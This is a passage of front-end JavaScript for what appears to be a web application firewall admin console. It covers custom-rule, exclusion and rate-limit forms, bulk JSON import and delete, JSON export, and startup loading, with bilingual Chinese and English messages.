      showStatus("自定义规则已保存。", "success");
      await loadCustomRules();
    } catch (err) {
      errEl.textContent = err.message || "请求失败";
      errEl.hidden = false;
    }
  });

  // Exclusion Modal Form
  $("#exclusion-form")?.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    if (controlsLocked) return;
    const errEl = $("#excl-form-error");
    const pathKind = $("#excl-path-kind").value;
    const pathVal = $("#excl-path").value.trim();
    if (pathVal && !pathVal.startsWith("/")) {
      errEl.textContent = pickL("请求路径必须以 / 开头。", "Request path must start with /.");
      errEl.hidden = false;
      return;
    }
    const payload = {
      enabled: Boolean($("#excl-enabled").checked),
    };
    const id = $("#excl-id").value.trim();
    if (id) payload.id = id;
    if ($("#excl-rule-id").value.trim()) payload.rule_id = $("#excl-rule-id").value.trim();
    if ($("#excl-rule-group").value) payload.rule_group = $("#excl-rule-group").value;
    if ($("#excl-method").value) payload.method = $("#excl-method").value;
    if (pathVal) payload[pathKind === "path" ? "path" : "path_prefix"] = pathVal;
    if ($("#excl-entry-id").value.trim()) payload.entry_id = $("#excl-entry-id").value.trim();
    if ($("#excl-host").value.trim()) payload.host = $("#excl-host").value.trim();

    if (!payload.rule_id && !payload.rule_group && !pathVal && !payload.method && !payload.entry_id && !payload.host) {
      errEl.textContent = pickL("请至少填写一个放行维度。", "Specify at least one exclusion dimension.");
      errEl.hidden = false;
      return;
    }
    errEl.hidden = true;
    try {
      if (appState.editingExclId) {
        await apiJSON(`api/exclusions/${encodeURIComponent(appState.editingExclId)}`, { method: "PUT", body: payload });
      } else {
        await apiJSON("api/exclusions", { method: "POST", body: payload });
      }
      closeModal($("#exclusion-dialog"));
      showStatus("放行例外已保存。", "success");
      await loadExclusions();
    } catch (err) {
      errEl.textContent = err.message || "请求失败";
      errEl.hidden = false;
    }
  });

  // Rate Rule Modal Form
  $("#rate-rule-form")?.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    if (controlsLocked) return;
    const errEl = $("#rr-form-error");
    const id = $("#rr-id").value.trim();
    const qps = Number($("#rr-qps").value) || 0;
    const globalQps = Number($("#rr-global-qps").value) || 0;
    if (!id) {
      errEl.textContent = pickL("请填写频控规则 ID。", "Enter a rate rule ID.");
      errEl.hidden = false;
      return;
    }
    if (qps <= 0 && globalQps <= 0) {
      errEl.textContent = pickL("单源 QPS 或全局 QPS 至少需一项大于 0。", "Configure per-source QPS or global QPS > 0.");
      errEl.hidden = false;
      return;
    }
    const methods = $$('#rr-methods input[type="checkbox"]:checked').map((cb) => cb.value);
    const durations = $("#rr-ban-durations")
      .value.split(",")
      .map((s) => Number(s.trim()))
      .filter((n) => Number.isFinite(n) && n > 0)
      .slice(0, 4);
    const payload = {
      id,
      enabled: Boolean($("#rr-enabled").checked),
      action: $("#rr-action").value || "deny",
      qps,
      burst: Number($("#rr-burst").value) || qps,
    };
    if ($("#rr-path-prefix").value.trim()) payload.path_prefix = $("#rr-path-prefix").value.trim();
    if ($("#rr-entry-id").value.trim()) payload.entry_id = $("#rr-entry-id").value.trim();
    if (methods.length) payload.methods = methods;
    if (globalQps > 0) {
      payload.global_qps = globalQps;
      payload.global_burst = Number($("#rr-global-burst").value) || globalQps;
    }
    if (Number($("#rr-penalty").value) > 0) payload.penalty_factor = Number($("#rr-penalty").value);
    if (durations.length) payload.ban_durations_sec = durations;

    errEl.hidden = true;
    try {
      if (appState.editingRateId) {
        await apiJSON(`api/rate-rules/${encodeURIComponent(appState.editingRateId)}`, { method: "PUT", body: payload });
      } else {
        await apiJSON("api/rate-rules", { method: "POST", body: payload });
      }
      closeModal($("#rate-rule-dialog"));
      showStatus("频控规则已保存。", "success");
      await loadRateLimitsAndBans();
    } catch (err) {
      errEl.textContent = err.message || "请求失败";
      errEl.hidden = false;
    }
  });

  // Bulk Import Modal
  $("#import-file-input")?.addEventListener("change", async () => {
    const file = $("#import-file-input").files?.[0];
    if (!file) return;
    $("#import-json-input").value = await file.text();
  });

  const submitImport = async (dryRun) => {
    const errEl = $("#import-form-error");
    const preview = $("#import-preview-box");
    let parsed;
    try {
      parsed = JSON.parse($("#import-json-input").value || "");
    } catch {
      errEl.textContent = pickL("JSON 格式无效，请检查语法。", "Invalid JSON syntax.");
      errEl.hidden = false;
      return;
    }
    const items = Array.isArray(parsed) ? parsed : parsed.rules || parsed.exclusions || parsed.items;
    if (!Array.isArray(items)) {
      errEl.textContent = pickL("请提供有效的 JSON 数组或导出对象。", "Provide a valid JSON array or export object.");
      errEl.hidden = false;
      return;
    }
    errEl.hidden = true;
    const isExcl = appState.importKind === "exclusions";
    const endpoint = isExcl ? "api/exclusions/import" : "api/rules/import";
    const body = {
      conflict_mode: $("#import-conflict-mode").value,
      dry_run: dryRun,
      [isExcl ? "exclusions" : "rules"]: items,
    };
    try {
      const res = await apiJSON(endpoint, { method: "POST", body });
      if (dryRun) {
        preview.textContent = `预校验通过：新增 ${res.added || 0} · 更新 ${res.updated || 0} · 跳过 ${res.skipped || 0} · 导入后总计 ${res.total_after ?? 0}`;
        preview.hidden = false;
      } else {
        closeModal($("#import-dialog"));
        showStatus(`导入成功：新增 ${res.added || 0} · 更新 ${res.updated || 0} · 跳过 ${res.skipped || 0} · 总计 ${res.total_after ?? 0}`, "success");
        await (isExcl ? loadExclusions() : loadCustomRules());
      }
    } catch (err) {
      errEl.textContent = err.message || "请求失败";
      errEl.hidden = false;
    }
  };
  $("#import-dry-run-btn")?.addEventListener("click", () => submitImport(true));
  $("#import-commit-btn")?.addEventListener("click", () => submitImport(false));

  // Re-render dynamic UI cleanly on live locale change
  if (window.NREUI && window.NREUI.i18n && typeof window.NREUI.i18n.onChange === "function") {
    window.NREUI.i18n.onChange(() => {
      if (appState.overview) renderOverview();
      if (appState.entries.length) renderEntries();
      if (appState.managed.items.length) {
        renderManagedCategoryGrid();
        renderManagedRulesTable();
      }
      if (appState.custom.items.length) renderCustomRules();
      if (appState.exclusions.items.length) renderExclusions();
      if (appState.rateRules.items.length) renderRateRules();
      if (appState.bans.items.length) renderBans();
      if (appState.events.items.length) renderEvents();
      if (appState.simResult) renderSimResult();
      syncWriteControls();
    });
  }
};

const runBulkAction = async (kind, action) => {
  const isRules = kind === "rules";
  const ids = Array.from(isRules ? appState.custom.selected : appState.exclusions.selected);
  if (!ids.length) return;
  if (action === "delete") {
    const ok = await confirmAction({
      title: "批量删除",
      desc: pickL(`确认批量删除选中的 ${ids.length} 条记录？此操作无法恢复。`, `Permanently delete ${ids.length} selected items?`),
      acceptLabel: "批量删除",
      danger: true,
    });
    if (!ok) return;
  }
  try {
    await apiJSON(`api/${kind}/bulk`, { method: "POST", body: { action, ids } });
    showStatus("批量操作已完成。", "success");
    await (isRules ? loadCustomRules() : loadExclusions());
  } catch (err) {
    showStatus(err.message || "请求失败", "danger");
  }
};

const exportJSON = async (endpoint, filename) => {
  try {
    const data = await apiJSON(endpoint);
    const blob = new Blob([JSON.stringify(data, null, 2)], { type: "application/json" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = filename;
    document.body.append(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
    showStatus("导出完成。", "success");
  } catch (err) {
    showStatus(err.message || "请求失败", "danger");
  }
};

let eventsBound = false;

const start = async () => {
  const seq = ++refreshSequence;
  if (!eventsBound) {
    eventsBound = true;
    bindEvents();
  }
  setLoading(true, "正在加载防护状态…");
  try {
    await loadAgents();
    if (seq !== refreshSequence) return;
    if (!selectedAgentID) {
      showTopState("no-node");
      return;
    }
    if (new URLSearchParams(window.location.search).get("view") === "ip") appState.view = "ip";
    if (!await loadOverview() || seq !== refreshSequence) return;
    showTopState("ready");
    switchView(appState.view, { skipFetch: appState.view === "overview" });
  } catch (err) {
    const copy = failureCopy(err);
    showTopState(copy.kind, copy);
  } finally {
    if (seq === refreshSequence) setLoading(false);
  }
};

start();
